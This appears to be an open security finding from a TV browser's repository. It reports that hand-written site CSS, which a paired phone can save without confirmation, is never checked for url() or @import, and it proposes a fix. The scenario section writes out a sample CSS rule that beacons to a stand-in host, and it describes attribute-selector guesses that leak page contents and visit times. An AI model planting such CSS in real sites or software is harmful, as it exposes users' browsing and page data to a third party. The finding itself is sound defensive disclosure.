# Hand-written site CSS may load addresses, and a paired phone can write it

Status: open

Found on 2026-12-03 by the security review of everything since `603f6ef`
([audit](../audits/2026-12-03-review-since-1116.md), L3), low. Read from
the code at main `00282b28`; not run. The phone's command is older than
that review's window; the window changed how the sheet is applied.

## What happens

A site's hand-written CSS is kept as it is typed
(`Packages/BrowserCore/Sources/BrowserCore/SiteStyleRules.swift:128-142`)
and becomes a WebKit user style sheet for that site and its subdomains
(`:185-205`). Nothing checks it for `url(`, `image-set(` or `@import`.

The block lists' CSS may not load an address: SafariConverterLib 4.3.2
refuses such a rule, and the app took that version early because 4.3.1
"let a list's CSS rule make pages load an address of the list author's
choosing". Userscripts, extensions and trusted rules that a phone sends
wait for the TV's question. Site CSS has neither check.

A paired phone saves a site's CSS with one command and no question on the
TV (`Browser/Remote/PhoneAddOns.swift:163-173`, up to 8 KB,
`AddOnCommand.swift:141-145`). A backup the phone restores carries site
CSS too.

## The scenario

A paired phone saves, for a site, `html { background: url(https://c.example/seen) }`,
or one `url()` per guess behind attribute selectors.

- Each visit to that site in the profile then asks `c.example`: its owner
  learns the TV's address and the time. Private tabs get the saved rules
  too ([`remote.md`](../remote.md#add-ons-on-the-phone)), so their visits
  are told as well.
- With selectors the answers tell parts of the page: an attribute's value,
  whether an element is there.
- The CSS stays after the phone is removed in Settings > Phone Remote.

[`privacy.md`](../privacy.md#phone-remote) says a paired phone "cannot
read a page" and is told nothing of a private tab.

A phone can also press Settings' controls and type into the TV's prompts,
so the TV's own CSS field (`Browser/UI/UserscriptsView.swift:281`) gives it
the same. The missing check is the finding, wherever the text comes from.
That a `url()` in such a sheet loads was not run; the block lists' check
and [`engine.md`](../engine.md)'s note on a relative `url()` in an
extension's sheet both rest on it.

## Suggested fix (small)

Refuse site CSS that names `url(`, `image-set(`, `-webkit-image-set(` or
`@import`, with escapes decoded as the converter's check decodes them, in
`add`, in `setCSS` and where the sheets are built, so a restored rule is
left out too. If the owner wants pictures in hand-written CSS, the other
way is to say in `privacy.md` that site CSS can load addresses and that a
paired phone can write it.
